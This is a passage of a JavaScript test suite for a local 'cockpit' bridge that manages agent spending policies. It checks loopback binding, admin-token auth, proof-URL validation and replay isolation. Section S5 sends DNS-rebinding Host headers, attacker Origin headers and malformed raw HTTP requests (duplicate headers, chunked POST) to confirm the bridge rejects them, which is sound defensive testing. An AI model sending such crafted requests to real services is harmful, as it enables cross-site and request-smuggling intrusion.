// 5. SWARM TELEMETRY 4-PANEL RENDERING & `cockpit_bridge.py` LOOPBACK GUARD
// ===========================================================================

test("S5. Swarm Telemetry (`valun demo swarm --json`) 4-panel rendering & cockpit_bridge.py Origin/Host loopback enforcement", async (t) => {
  const C = await COCKPIT_MOD_PROMISE;

  // 1. Generate a real offline ERC-8004 `#proof=v1z...` URL from valun_core and combine with exact valun_swarm_demo.py JSON schema
  const swarmJsonStr = runReadonlyPython(`
import json
from valun_core import erc8004_accountability as E8

built = E8.build_offline_erc8004_demo_bundle(agent_id=101, agent_name="valun-swarm-coder")
art = built["artifacts"]
swarm_out = {
    "ok": True,
    "elapsed_s": 13.84,
    "passport": {
        "envelope_magic": "VALUNPQ1",
        "envelope_bytes": 2918,
        "default_cap": 0,
        "root_cap_sats": 20000,
        "subwarrant_cap_sats": 5000,
        "subwarrant_ttl_sec": 60,
        "max_delegation_depth": 3,
        "depth4_rejected": True,
    },
    "netting": {
        "gross_sats": 9500,
        "cancelled_sats": 9000,
        "residual_sats": 500,
        "compression_pct": 94.74,
        "l1_txs": 0,
        "gas_sats": 0,
    },
    "jailbreak": {
        "attempted_sats": 50000,
        "blocked": True,
        "error_code": "E_CAP_EXCEEDED",
        "leaked_sats": 0,
        "denial_receipt_verified": True,
    },
    "bitcoin_spv": {
        "bitcoind_version": "v28.1.0",
        "network": "regtest",
        "txid": "8b6e37e116c1c67f27a8d6989e623b0b7ca8895e09f72a78dc4b030af3297f41",
        "amount_sats": 500,
        "confirmations": 6,
        "block_height": 108,
        "merkle_depth": 1,
        "verified": True,
    },
    "erc8004": {
        "mode": "offline_fixture",
        "evidence_hash": art.evidence_hash,
        "proof_url": art.zero_rpc_proof_url,
        "proof_url_len": len(art.zero_rpc_proof_url),
        "node_verified": True,
        "zero_rpc": True,
        "validation_score": 100,
        "verify_elapsed_ms": 15.6,
    },
}
print(json.dumps(swarm_out))
`);

  const doc = new MiniDocument();
  const state = C.ingestSwarmTelemetry(swarmJsonStr, C.createCockpitState(), 1800000100);
  C.renderCockpitDom(doc, state);

  // Verify Top Bar + all 4 Panels rendered accurately
  assert.ok(doc.getElementById("pq-seal-badge").textContent.includes("VALUNPQ1"));
  assert.ok(doc.getElementById("p1-root-cap").textContent.includes("20,000 sats"));
  assert.equal(state.warrants.length, 3);
  assert.ok(doc.getElementById("subwarrant-tree-root").textContent.includes("Coder"));
  assert.ok(doc.getElementById("subwarrant-tree-root").textContent.includes("TTL:"));
  assert.ok(doc.getElementById("subwarrant-tree-root").textContent.includes("Heartbeat Lease:"));
  assert.ok(doc.getElementById("denial-stream-root").textContent.includes("E_CAP_EXCEEDED"));
  assert.ok(doc.getElementById("denial-stream-root").textContent.includes("E_MAX_DEPTH"));
  assert.equal(doc.getElementById("p4-compression-pct").textContent, "94.74%");
  assert.ok(doc.getElementById("p4-spv-txid").textContent.includes("8b6e37e116c1c67f27a8d6989e623b0b7ca8895e09f72a78dc4b030af3297f41"));
  assert.ok(doc.getElementById("p4-proof-url").textContent.includes("valun_proof_viewer.html#proof=v1z."));
  assert.equal(doc.getElementById("btn-copy-proof-url").disabled, false);
  assert.equal(doc.getElementById("btn-open-proof-viewer").disabled, false);

  // 2. Verify `cockpit_bridge.py` rejects non-loopback bind (`0.0.0.0`) fail-closed
  const badBind = cp.spawnSync(PYTHON_BIN, bridgeCliArgs(["--host", "0.0.0.0"]), {
    cwd: os.tmpdir(),
    encoding: "utf8",
  });
  assert.equal(badBind.status, 2);
  assert.ok(badBind.stderr.includes("E_NON_LOOPBACK_HOST"));

  // 3. Spawn `cockpit_bridge.py` on 127.0.0.1 with `--swarm-json` and verify Host / Origin / CSP guards
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "valun-cockpit-bridge-"));
  const swarmFile = path.join(tmpDir, "swarm.json");
  fs.writeFileSync(swarmFile, swarmJsonStr, "utf8");

  let bridgeProc = null;
  t.after(async () => {
    if (bridgeProc) await bridgeProc.stop();
    try {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    } catch {}
  });

  bridgeProc = await spawnReadyJsonProcess(
    PYTHON_BIN,
    bridgeCliArgs(["--host", "127.0.0.1", "--port", "0", "--swarm-json", swarmFile]),
  );
  const bPort = bridgeProc.readyInfo.port;

  // Legitimate loopback GET / returns HTML + strict CSP
  const okHtml = await rawHttpRequest({ port: bPort, reqPath: "/" });
  assert.equal(okHtml.status, 200);
  assert.ok(String(okHtml.headers["content-security-policy"]).includes("default-src 'none'"));
  assert.ok(okHtml.text.includes("VALUN · OWNER COCKPIT"));

  // DNS-rebinding Host header -> 403 E_HOST_FORBIDDEN
  const badHost = await rawHttpRequest({
    port: bPort,
    reqPath: "/cockpit/snapshot",
    headers: { Host: "dns-rebind.attacker.invalid:8780" },
  });
  assert.equal(badHost.status, 403);
  assert.equal(JSON.parse(badHost.text).error_code, "E_HOST_FORBIDDEN");

  // Cross-origin CSRF & null Origin -> 403 E_ORIGIN_FORBIDDEN
  const badOrigin = await rawHttpRequest({
    port: bPort,
    reqPath: "/cockpit/snapshot",
    headers: { Origin: "https://evil.attacker.invalid" },
  });
  assert.equal(badOrigin.status, 403);
  assert.equal(JSON.parse(badOrigin.text).error_code, "E_ORIGIN_FORBIDDEN");

  const nullOrigin = await rawHttpRequest({
    port: bPort,
    reqPath: "/cockpit/snapshot",
    headers: { Origin: "null" },
  });
  assert.equal(nullOrigin.status, 403);
  assert.equal(JSON.parse(nullOrigin.text).error_code, "E_ORIGIN_FORBIDDEN");

  // V120-07 strict HTTP/1.1 header enforcement on cockpit_bridge.py
  const dupHost = await sendRawTcpHttp(
    bPort,
    `GET /cockpit/snapshot HTTP/1.1\r\nHost: 127.0.0.1:${bPort}\r\nHost: 127.0.0.1:${bPort}\r\nConnection: close\r\n\r\n`,
  );
  assert.equal(dupHost.status, 400);
  assert.equal(JSON.parse(dupHost.body).error_code, "E_INVALID_REQUEST");

  const dupSig = await sendRawTcpHttp(
    bPort,
    `GET /cockpit/snapshot HTTP/1.1\r\nHost: 127.0.0.1:${bPort}\r\nX-Valun-Owner-Signature: aa\r\nX-Valun-Owner-Signature: bb\r\nConnection: close\r\n\r\n`,
  );
  assert.equal(dupSig.status, 400);
  assert.equal(JSON.parse(dupSig.body).error_code, "E_INVALID_REQUEST");

  const missingHost = await sendRawTcpHttp(
    bPort,
    `GET /cockpit/snapshot HTTP/1.1\r\nConnection: close\r\n\r\n`,
  );
  assert.equal(missingHost.status, 400);
  assert.equal(JSON.parse(missingHost.body).error_code, "E_INVALID_REQUEST");

  const chunkedPost = await sendRawTcpHttp(
    bPort,
    `POST /mcp HTTP/1.1\r\nHost: 127.0.0.1:${bPort}\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n`,
  );
  assert.equal(chunkedPost.status, 400);
  assert.equal(JSON.parse(chunkedPost.body).error_code, "E_INVALID_REQUEST");

  // ValunCockpitClient connects directly to cockpit_bridge.py and auto-hydrates /cockpit/snapshot
  const bridgeClient = new C.ValunCockpitClient({ proxyUrl: `http://127.0.0.1:${bPort}` });
  await bridgeClient.fetchHealth();
  assert.equal(bridgeClient.state.bridgeDetected, true);
  assert.equal(bridgeClient.state.netting.compressionPct, 94.74);
  assert.equal(bridgeClient.state.warrants.length, 3);
});

// ===========================================================================
// 6. STDLIB-ONLY BRIDGE AUDIT, `admin_token` AUTH & MANAGED SQLITE WAL BRIDGE
// ===========================================================================

test("S6. cockpit_bridge.py pure-stdlib AST audit, admin_token /admin/policy enforcement, and Depth-3 SQLite WAL bridge hydration", async (t) => {
  const C = await COCKPIT_MOD_PROMISE;

  // 1. Verify cockpit_bridge.py uses only Python 3.12+ stdlib + internal valun_core/enclave (zero external deps)
  const astCheck = runReadonlyPython(
    `
import ast, json, os, sys
from pathlib import Path

src = Path(os.environ["BRIDGE_PATH"]).read_text(encoding="utf-8")
tree = ast.parse(src)
allowed = set(sys.stdlib_module_names) | {"valun_core", "enclave"}
non_stdlib = []
for node in ast.walk(tree):
    if isinstance(node, ast.Import):
        for alias in node.names:
            top = alias.name.split(".")[0]
            if top not in allowed:
                non_stdlib.append(top)
    elif isinstance(node, ast.ImportFrom) and node.level == 0 and node.module:
        top = node.module.split(".")[0]
        if top not in allowed:
            non_stdlib.append(top)
print(json.dumps({"non_stdlib": non_stdlib}))
`,
    { BRIDGE_PATH: BRIDGE_PY_PATH },
  );
  assert.deepEqual(JSON.parse(astCheck).non_stdlib, []);

  // 2. Provision a passport with Depth 1 -> Depth 2 -> Depth 3 sub-warrants and an admin_token file
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "valun-cockpit-managed-"));
  let bridgeProc = null;
  t.after(async () => {
    if (bridgeProc) await bridgeProc.stop();
    try {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    } catch {}
  });

  const adminTokenSecret = "valun-ephemeral-admin-token-99887766";
  const prepJson = runReadonlyPython(
    `
import json, os, secrets
from pathlib import Path
from valun_core import delegation as D, passport as P, runtime_proxy as RP
from valun_core.pq_hybrid_envelope import generate_hybrid_keypair
from valun_core.schnorr import KeyPair

work = Path(os.environ["MANAGED_TMP"])
owner_kp = KeyPair.from_seed(b"managed-bridge-owner")
root_kp = KeyPair.from_seed(b"managed-bridge-root")
d1_kp = KeyPair.from_seed(b"managed-bridge-d1")
d2_kp = KeyPair.from_seed(b"managed-bridge-d2")
d3_kp = KeyPair.from_seed(b"managed-bridge-d3")

seal_seed = secrets.token_bytes(96)
seal_kp = generate_hybrid_keypair(seed96=seal_seed)
seal_file = work / "seal.key"
seal_file.write_text(seal_seed.hex() + "\\n", encoding="ascii")

tok_file = work / "admin.token"
tok_file.write_text(os.environ["ADMIN_TOK"] + "\\n", encoding="utf-8")

pp = P.create_passport(owner_kp, root_agent_key=root_kp, unit="USD_CENTS")
pol = P.OwnerPolicy.sign_new(
    owner_kp,
    passport_id=pp.passport_id,
    root_agent_pubkey=root_kp.pubkey.hex(),
    policy_seq=1,
    unit="USD_CENTS",
    root_cap=20000,
    per_tx_cap=5000,
    daily_cap=20000,
    allowed_domains=["127.0.0.1", "localhost"],
    allowed_schemes=["https"],
    max_delegation_depth=3,
)
P.apply_owner_policy(pp, pol)
pp_file = work / "managed.valun"
db_file = work / "managed.sqlite"
P.export_passport_file(pp, pp_file, seal_kp)

with RP.PassportRuntime.open_sealed(pp_file, seal_kp, db_file) as rt:
    m1 = rt.call_tool("valun_delegate_budget", {
        "op": "mint", "request_id": "m1", "delegate_pubkey": d1_kp.pubkey.hex(),
        "cap": "5000", "ttl_sec": 60, "domains": ["127.0.0.1", "localhost"],
    })
    sw1 = D.SubWarrant.from_dict(m1["warrant"], verify=True)
    sw2 = D.mint_subwarrant(issuer_signer=d1_kp, policy=pol, delegate_pubkey=d2_kp.pubkey.hex(), cap=2000, ttl_sec=55, domains=["127.0.0.1"], parent=sw1, parent_remaining=5000)
    rt.call_tool("valun_delegate_budget", {"op": "mint", "request_id": "m2", "signed_warrant": sw2.to_dict()})
    sw3 = D.mint_subwarrant(issuer_signer=d2_kp, policy=pol, delegate_pubkey=d3_kp.pubkey.hex(), cap=500, ttl_sec=50, domains=["127.0.0.1"], parent=sw2, parent_remaining=2000)
    rt.call_tool("valun_delegate_budget", {"op": "mint", "request_id": "m3", "signed_warrant": sw3.to_dict()})
    rt.export_sealed(pp_file)

kill_pol = P.OwnerPolicy.sign_new(
    owner_kp,
    passport_id=pp.passport_id,
    root_agent_pubkey=root_kp.pubkey.hex(),
    policy_seq=2,
    unit="USD_CENTS",
    root_cap=0,
    per_tx_cap=0,
    daily_cap=0,
    allowed_domains=[],
    allowed_schemes=["https"],
    kill_switch=True,
    max_delegation_depth=0,
).to_dict()

print(json.dumps({
    "passport_path": str(pp_file),
    "seal_key_path": str(seal_file),
    "state_db_path": str(db_file),
    "token_path": str(tok_file),
    "kill_pol": kill_pol,
}))
`,
    { MANAGED_TMP: tmpDir, ADMIN_TOK: adminTokenSecret },
  );
  const prep = JSON.parse(prepJson);

  bridgeProc = await spawnReadyJsonProcess(
    PYTHON_BIN,
    bridgeCliArgs([
      "--host",
      "127.0.0.1",
      "--port",
      "0",
      "--passport",
      prep.passport_path,
      "--seal-key",
      prep.seal_key_path,
      "--state-db",
      prep.state_db_path,
      "--repo-root",
      VALUN_REPO_ROOT,
      "--admin-token-file",
      prep.token_path,
    ]),
  );

  const vault = C.createEphemeralOwnerVault();
  const state = C.createCockpitState();
  const client = new C.ValunCockpitClient({
    proxyUrl: bridgeProc.readyInfo.cockpit_url,
    vault,
    state,
  });

  await client.fetchHealth();
  assert.equal(state.unit, "USD_CENTS");
  assert.equal(state.rootCap, 20000);
  assert.equal(state.warrants.length, 3);
  assert.deepEqual(
    state.warrants.map((w) => w.depth),
    [1, 2, 3],
    "Expected Depth 1 -> Depth 2 -> Depth 3 sub-warrant chain hydrated from SQLite WAL",
  );

  // Wrong admin_token fails closed with HTTP 403 E_ADMIN_AUTH_REQUIRED
  vault.unlock({ adminToken: "wrong-admin-token-0000000000" });
  await assert.rejects(
    () =>
      client.submitPolicyUpdate({
        rootCap: 0,
        perTxCap: 0,
        dailyCap: 0,
        killSwitch: true,
        preSignedPolicy: prep.kill_pol,
      }),
    (err) => err.code === "E_ADMIN_AUTH_REQUIRED",
  );

  // Valid admin_token in ephemeral RAM authorizes pre-signed $0 Kill Switch through cockpit_bridge -> valun-proxy!
  vault.unlock({ adminToken: adminTokenSecret });
  const ks = await client.submitPolicyUpdate({
    rootCap: 0,
    perTxCap: 0,
    dailyCap: 0,
    killSwitch: true,
    preSignedPolicy: prep.kill_pol,
  });
  assert.equal(ks.ok, true);
  assert.equal(ks.root_cap, 0);
  assert.equal(ks.kill_switch, true);
  assert.equal(C.formatUnitAmount(state.rootCap, "USD_CENTS"), "$0.00");

  // H-05 write-through: the sealed .valun file on disk immediately reflects policy_seq=2 kill_switch=True
  const sealedAfter = JSON.parse(
    runReadonlyPython(
      `
import json, os
from valun_core import passport as P
seal_kp = P.load_seal_key(os.environ["SEAL_KEY"])
pp = P.import_passport_file(os.environ["PP_FILE"], seal_kp)
print(json.dumps({"policy_seq": pp.policy.policy_seq, "kill_switch": pp.policy.kill_switch, "root_cap": pp.policy.root_cap}))
`,
      { SEAL_KEY: prep.seal_key_path, PP_FILE: prep.passport_path },
    ),
  );
  assert.equal(sealedAfter.policy_seq, 2);
  assert.equal(sealedAfter.kill_switch, true);
  assert.equal(sealedAfter.root_cap, 0);

  // M-01 / V120-08: live snapshot refresh sees kill_switch=True and warrant heartbeat leases
  const snapAfter = await client.fetchBridgeSnapshot();
  assert.equal(snapAfter.policy.kill_switch, true);
  assert.equal(snapAfter.state.warrants.every((w) => Number(w.heartbeat_lease_sec) > 0), true);
});

// ===========================================================================
// 7. V120-FINAL-04 / M5 / M6 / M7 / L2: END-TO-END BRIDGE PROOF VIEWER & REPLAY ISOLATION
// ===========================================================================

test("S7. V120-FINAL-04 / M5 / M6 / M7 / L2: bridge serves Proof Viewer ES modules HTTP 200, verifies full swarm_demo #proof=v1z. URL end-to-end, rejects truncated/zlib fragments, and isolates Replay from Live state", async (t) => {
  const C = await COCKPIT_MOD_PROMISE;

  // 1. M5: Replay telemetry on /cockpit/snapshot MUST NOT overwrite authoritative live proxy balances
  const liveClient = new C.ValunCockpitClient({
    proxyUrl: "http://127.0.0.1:8787",
    fetchImpl: async (reqUrl) => {
      if (String(reqUrl).endsWith("/health")) {
        return {
          ok: true,
          status: 200,
          headers: { get: (k) => (String(k).toLowerCase() === "x-valun-cockpit-bridge" ? "1" : null) },
          json: async () => ({
            ok: true,
            passport_id: "live-passport-id-001",
            root_agent_pubkey: "02" + "11".repeat(32),
            status: "active",
            policy_seq: 3,
            state_seq: 7,
            unit: "SATS",
            total_spent: 200,
            reserved: 0,
            remaining: 800,
          }),
        };
      }
      if (String(reqUrl).endsWith("/cockpit/snapshot")) {
        return {
          ok: true,
          status: 200,
          headers: { get: () => null },
          json: async () => ({
            ok: true,
            proxy_live: true,
            swarm_telemetry: {
              ok: true,
              passport: {
                passport_id: "replay-passport-override-attempt",
                root_cap_sats: 5000,
                total_spent_sats: 0,
                remaining_sats: 5000,
                state_seq: 1,
              },
              netting: { gross_sats: 9500, cancelled_sats: 9000, residual_sats: 500, compression_pct: 94.74 },
            },
          }),
        };
      }
      throw new Error(`Unexpected URL: ${reqUrl}`);
    },
  });

  await liveClient.fetchHealth();
  assert.equal(liveClient.state.mode, "live");
  assert.equal(liveClient.state.passportId, "live-passport-id-001");
  assert.equal(liveClient.state.totalSpent, 200);
  assert.equal(liveClient.state.remaining, 800);
  assert.equal(liveClient.state.stateSeq, 7);
  assert.ok(liveClient.state.replaySnapshot, "Expected isolated replaySnapshot on live state");
  assert.equal(liveClient.state.replaySnapshot.mode, "replay");
  assert.equal(liveClient.state.replaySnapshot.remaining, 5000);

  // Explicit user switch into Replay Mode must set mode="replay" (never claiming "live") and snapshot prior live accounting
  C.ingestSwarmTelemetry(C.buildBuiltinSwarmDemoFixture(1800000200), liveClient.state, 1800000200);
  assert.equal(liveClient.state.mode, "replay");
  assert.equal(liveClient.state.liveSnapshot.totalSpent, 200);
  assert.equal(liveClient.state.liveSnapshot.remaining, 800);
  assert.equal(liveClient.state.liveSnapshot.stateSeq, 7);

  // 2. M7: Malformed, truncated, and zlib-wrapped #proof= fragments fail closed
  const truncatedPrefix = "enclave/valun_proof_viewer.html#proof=v1z.7Z3rcxTHksX_FQefjd1d1VXd7W8g...";
  assert.equal(C.sanitizeProofViewerUrl(truncatedPrefix), null);
  assert.equal(C.sanitizeProofViewerUrl("valun_proof_viewer.html#proof=v1z.abcde"), null); // len % 4 === 1
  const truncDoc = new MiniDocument();
  const truncState = C.ingestSwarmTelemetry(
    { ok: true, erc8004: { proof_url_prefix: truncatedPrefix, validation_score: 100, node_verified: true } },
    C.createCockpitState(),
    1800000210,
  );
  assert.equal(truncState.erc8004.isTruncatedPrefix, true);
  assert.equal(truncState.erc8004.safeProofUrl, null);
  C.renderCockpitDom(truncDoc, truncState);
  assert.equal(truncDoc.getElementById("btn-copy-proof-url").disabled, true);
  assert.equal(truncDoc.getElementById("btn-open-proof-viewer").disabled, true);

  // Old zlib-wrapped (0x78 0x9c) fragment and corrupt raw-DEFLATE fragment are rejected by verifyCockpitProofUrl
  await assert.rejects(
    () => C.verifyCockpitProofUrl("valun_proof_viewer.html#proof=v1z.eJyrVkrLzClJLSpWsoqOrQUAJusFaw"),
    (err) => err.code === "E_FRAGMENT_FORMAT",
  );
  await assert.rejects(
    () => C.verifyCockpitProofUrl("valun_proof_viewer.html#proof=v1z.____"),
    (err) => err.code === "E_FRAGMENT_FORMAT",
  );

  // Built-in demo fixture embeds a real raw-DEFLATE valun-erc8004-proof-bundle/1 URL
  const builtinFx = C.buildBuiltinSwarmDemoFixture(1800000220);
  const builtinChecked = await C.verifyCockpitProofUrl(builtinFx.erc8004.proof_url);
  assert.equal(builtinChecked.bundle.proofCore.schema, "valun-erc8004-proof-bundle/1");

  // 3. M6 / V120-FINAL-04 / L2: Spawn cockpit_bridge.py, fetch /valun_proof_viewer.html,
  //    /nipopow_verifier.mjs, and /verify_attestation_browser.js with HTTP 200, and execute
  //    full untruncated swarm_demo #proof=v1z. verification end-to-end!
  const swarmE8Json = runReadonlyPython(`
import json
from valun_core import erc8004_accountability as E8

built = E8.build_offline_erc8004_demo_bundle(
    agent_id=101,
    agent_name="valun-swarm-coder",
    agent_description="Valun v1.2.0 swarm demo offline ERC-8004 accountability bundle.",
)
art = built["artifacts"]
print(json.dumps({
    "proof_url": art.zero_rpc_proof_url,
    "proof_url_prefix": art.zero_rpc_proof_url[:64] + "...",
    "evidence_hash": art.evidence_hash,
    "operator_policy": built["js_policy"],
    "registration": art.registration_json,
    "validation_response": art.validation_response,
}))
`);
  const swarmE8 = JSON.parse(swarmE8Json);
  assert.ok(!swarmE8.proof_url.endsWith("..."));
  assert.ok(swarmE8.proof_url.includes("#proof=v1z."));

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "valun-cockpit-viewer-e2e-"));
  let bridgeProc = null;
  t.after(async () => {
    if (bridgeProc) await bridgeProc.stop();
    try {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    } catch {}
  });

  bridgeProc = await spawnReadyJsonProcess(
    PYTHON_BIN,
    bridgeCliArgs(["--host", "127.0.0.1", "--port", "0"]),
  );
  const bPort = bridgeProc.readyInfo.port;

  const [viewerRes, nipopowRes, attestRes, encViewerRes, encNipopowRes, encAttestRes] = await Promise.all([
    rawHttpRequest({ port: bPort, reqPath: "/valun_proof_viewer.html" }),
    rawHttpRequest({ port: bPort, reqPath: "/nipopow_verifier.mjs" }),
    rawHttpRequest({ port: bPort, reqPath: "/verify_attestation_browser.js" }),
    rawHttpRequest({ port: bPort, reqPath: "/enclave/valun_proof_viewer.html" }),
    rawHttpRequest({ port: bPort, reqPath: "/enclave/nipopow_verifier.mjs" }),
    rawHttpRequest({ port: bPort, reqPath: "/enclave/verify_attestation_browser.js" }),
  ]);

  assert.equal(viewerRes.status, 200);
  assert.ok(String(viewerRes.headers["content-type"]).includes("text/html"));
  assert.equal(nipopowRes.status, 200);
  assert.ok(String(nipopowRes.headers["content-type"]).includes("text/javascript"));
  assert.equal(attestRes.status, 200);
  assert.ok(String(attestRes.headers["content-type"]).includes("text/javascript"));
  assert.equal(encViewerRes.status, 200);
  assert.equal(encNipopowRes.status, 200);
  assert.equal(encAttestRes.status, 200);

  // Materialize strictly the bridge-served HTTP payloads into an isolated directory and import the module unmodified
  const viewerModMatch = /<script\s+type="module"\s+id="valun-proof-viewer-module">([\s\S]*?)<\/script>/.exec(viewerRes.text);
  assert.ok(viewerModMatch, "Bridge-served /valun_proof_viewer.html missing #valun-proof-viewer-module");
  fs.writeFileSync(path.join(tmpDir, "nipopow_verifier.mjs"), nipopowRes.text, "utf8");
  fs.writeFileSync(path.join(tmpDir, "verify_attestation_browser.js"), attestRes.text, "utf8");
  const servedViewerMjs = path.join(tmpDir, "served_proof_viewer.mjs");
  fs.writeFileSync(servedViewerMjs, viewerModMatch[1], "utf8");

  const V = await import(url.pathToFileURL(servedViewerMjs).href);

  // Feed swarm_demo telemetry (having BOTH proof_url and proof_url_prefix) into cockpit and launch into bridge-served viewer
  const fullState = C.ingestSwarmTelemetry(
    {
      ok: true,
      erc8004: {
        mode: "offline_fixture",
        evidence_hash: swarmE8.evidence_hash,
        proof_url: swarmE8.proof_url,
        proof_url_prefix: swarmE8.proof_url_prefix,
        node_verified: true,
        zero_rpc: true,
        validation_score: 100,
        verify_elapsed_ms: 12.1,
      },
    },
    C.createCockpitState(),
    1800000230,
  );
  assert.equal(fullState.erc8004.isTruncatedPrefix, false);
  assert.ok(fullState.erc8004.safeProofUrl);
  const fullDoc = new MiniDocument();
  C.renderCockpitDom(fullDoc, fullState);
  assert.equal(fullDoc.getElementById("btn-open-proof-viewer").disabled, false);

  const prevFetch = globalThis.fetch;
  let rpcCalls = 0;
  globalThis.fetch = async () => {
    rpcCalls += 1;
    throw new Error("ZERO_RPC_VIOLATION");
  };
  try {
    const receipt = await V.verifyErc8004ProofBundle(fullState.erc8004.safeProofUrl, swarmE8.operator_policy, {
      registrationJson: swarmE8.registration,
      validationResponse: swarmE8.validation_response,
    });
    assert.equal(receipt.ok, true);
    assert.equal(receipt.zeroRpc, true);
    assert.equal(receipt.validationScore, 100);
    assert.equal(receipt.evidenceHash, swarmE8.evidence_hash);
    assert.equal(rpcCalls, 0);

    // Built-in offline fixture URL also decodes and verifies 100/100 in the bridge-served viewer!
    const builtinDecoded = await V.decodeProofFragment(builtinFx.erc8004.proof_url);
    assert.equal(builtinDecoded.proofCore.schema, "valun-erc8004-proof-bundle/1");
    const builtinPolicy = {
      ...swarmE8.operator_policy,
      expectedBureauPubkeyHex: "03a144dd28fbf2d7d91bade4bcdaa014a2a6483de545c46ce86b7ac1a07e1d9a78",
      expectedFrostQuorumPubkeyHex: "02d8ccc5971760909ff3e0f144fdb2a8eff8bf27b1194d19a338b23dd4ef62dc5c",
    };
    const builtinReceipt = await V.verifyErc8004ProofBundle(builtinFx.erc8004.proof_url, builtinPolicy);
    assert.equal(builtinReceipt.ok, true);
    assert.equal(builtinReceipt.validationScore, 100);
    assert.equal(rpcCalls, 0);
  } finally {
    globalThis.fetch = prevFetch;
  }
});

test("S8. R10: Reconnecting from Replay to live proxy (including $0-cap) resets Replay policy fields and UI inputs", async () => {
  const C = await COCKPIT_MOD_PROMISE;
  const st = C.createCockpitState();
  C.ingestSwarmTelemetry(C.buildBuiltinSwarmDemoFixture(1800000300), st, 1800000300);
  assert.equal(st.mode, "replay");
  assert.equal(st.rootCap, 20000);
  assert.equal(st.perTxCap, 5000);
  assert.equal(st.dailyCap, 20000);
  assert.deepEqual(st.allowedDomains, ["127.0.0.1", "localhost"]);
  assert.ok(st.warrants.length > 0);
  assert.ok(st.denials.length > 0);

  // Build minimal DOM with all 6 policy form inputs populated with Replay values
  const doc = new MiniDocument();
  C.ensureCockpitSkeleton(doc);
  const root = doc.getElementById("cockpit-app");
  const form = doc.createElement("form");
  form.id = "policy-update-form";
  for (const [id, val] of [
    ["form-root-cap", "20000"],
    ["form-per-tx-cap", "5000"],
    ["form-daily-cap", "20000"],
    ["form-domains", "127.0.0.1, localhost"],
    ["form-max-depth", "3"],
    ["form-kill-switch", ""],
  ]) {
    const inp = doc.createElement("input");
    inp.id = id;
    inp.value = val;
    inp.checked = false;
    form.appendChild(inp);
  }
  root.appendChild(form);

  C.renderCockpitDom(doc, st);
  assert.equal(doc.getElementById("form-root-cap").value, "20000");

  // Reconnect to an active $0-cap live passport (no bridge snapshot)
  C.applyHealthToState(st, {
    ok: true,
    passport_id: "00".repeat(32),
    root_agent_pubkey: "02" + "11".repeat(32),
    status: "active",
    policy_seq: 0,
    state_seq: 0,
    unit: "SATS",
    remaining: 0,
    total_spent: 0,
    reserved: 0,
  });
  assert.equal(st.mode, "live");
  assert.equal(st.rootCap, 0);
  assert.equal(st.perTxCap, 0);
  assert.equal(st.dailyCap, 0);
  assert.deepEqual(st.allowedDomains, []);
  assert.deepEqual(st.allowedSchemes, ["https"]);
  assert.equal(st.ownerPubkey, "");
  assert.equal(st.windowSpent, 0);
  assert.equal(st.lastPolicyReceipt, null);
  assert.equal(st.warrants.length, 0);
  assert.equal(st.denials.length, 0);
  assert.equal(st.bitcoinSpv, null);
  assert.equal(st.erc8004, null);
  assert.equal(st.liveSnapshot, null);

  C.renderCockpitDom(doc, st);
  assert.equal(doc.getElementById("form-root-cap").value, "0");
  assert.equal(doc.getElementById("form-per-tx-cap").value, "0");
  assert.equal(doc.getElementById("form-daily-cap").value, "0");
  assert.equal(doc.getElementById("form-domains").value, "");
  assert.equal(doc.getElementById("form-max-depth").value, "3");
  assert.equal(doc.getElementById("form-kill-switch").checked, false);

  // Mid-edit typing is preserved when live health repeats with identical policy state
  doc.getElementById("form-root-cap").value = "1234";
  C.renderCockpitDom(doc, st);
  assert.equal(doc.getElementById("form-root-cap").value, "1234");

  // Switching to a second live passport resets policy fields & syncs inputs again
  st.allowedDomains = ["stale.example"];
  C.applyHealthToState(st, {
    ok: true,
    passport_id: "ff".repeat(32),
    status: "active",
    policy_seq: 1,
    state_seq: 2,
    unit: "SATS",
    remaining: 500,
    total_spent: 100,
    reserved: 0,
  });
  assert.equal(st.rootCap, 600);
  assert.equal(st.perTxCap, 600);
  assert.equal(st.dailyCap, 600);
  assert.deepEqual(st.allowedDomains, []);
  C.renderCockpitDom(doc, st);
  assert.equal(doc.getElementById("form-root-cap").value, "600");
  assert.equal(doc.getElementById("form-domains").value, "");
});


test("S9. R4 F09 / V120-R3-03: Replay -> disconnected -> $0-cap Live resets Replay state and form inputs via dirtyFromReplay", async () => {
  const C = await COCKPIT_MOD_PROMISE;
  const st = C.createCockpitState();
  assert.equal(st.dirtyFromReplay, false);
  C.ingestSwarmTelemetry(C.buildBuiltinSwarmDemoFixture(1800000300), st, 1800000300);
  assert.equal(st.dirtyFromReplay, true);

  const doc = new MiniDocument();
  C.ensureCockpitSkeleton(doc);
  const form = doc.createElement("form");
  form.id = "policy-update-form";
  for (const id of ["form-root-cap", "form-per-tx-cap", "form-daily-cap", "form-domains", "form-max-depth", "form-kill-switch"]) {
    const inp = doc.createElement("input");
    inp.id = id;
    inp.value = "";
    inp.checked = false;
    form.appendChild(inp);
  }
  doc.getElementById("cockpit-app").appendChild(form);
  C.renderCockpitDom(doc, st);
  assert.equal(doc.getElementById("form-root-cap").value, "20000");

  // Simulate failed btn-connect transitioning Replay -> disconnected
  st.mode = "disconnected";
  assert.equal(st.dirtyFromReplay, true);
  C.applyHealthToState(st, {
    ok: true, passport_id: "00".repeat(32), root_agent_pubkey: "02" + "11".repeat(32),
    status: "active", policy_seq: 0, state_seq: 0, unit: "SATS", remaining: 0, total_spent: 0, reserved: 0,
  });
  assert.equal(st.mode, "live");
  assert.equal(st.dirtyFromReplay, false);
  assert.equal(st.rootCap, 0);
  assert.equal(st.perTxCap, 0);
  assert.equal(st.dailyCap, 0);
  assert.deepEqual(st.allowedDomains, []);
  assert.equal(st.warrants.length, 0);
  assert.equal(st.denials.length, 0);
  assert.equal(st.bitcoinSpv, null);
  assert.equal(st.erc8004, null);
  C.renderCockpitDom(doc, st);
  assert.equal(doc.getElementById("form-root-cap").value, "0");
  assert.equal(doc.getElementById("form-domains").value, "");

  // Live passport A -> disconnected -> $0-cap live passport B also wipes A's fields
  st.rootCap = 5000;
  st.allowedDomains = ["alpha.local"];
  st.mode = "disconnected";
  C.applyHealthToState(st, {
    ok: true, passport_id: "aa".repeat(32), status: "active", remaining: 0, total_spent: 0, reserved: 0,
  });
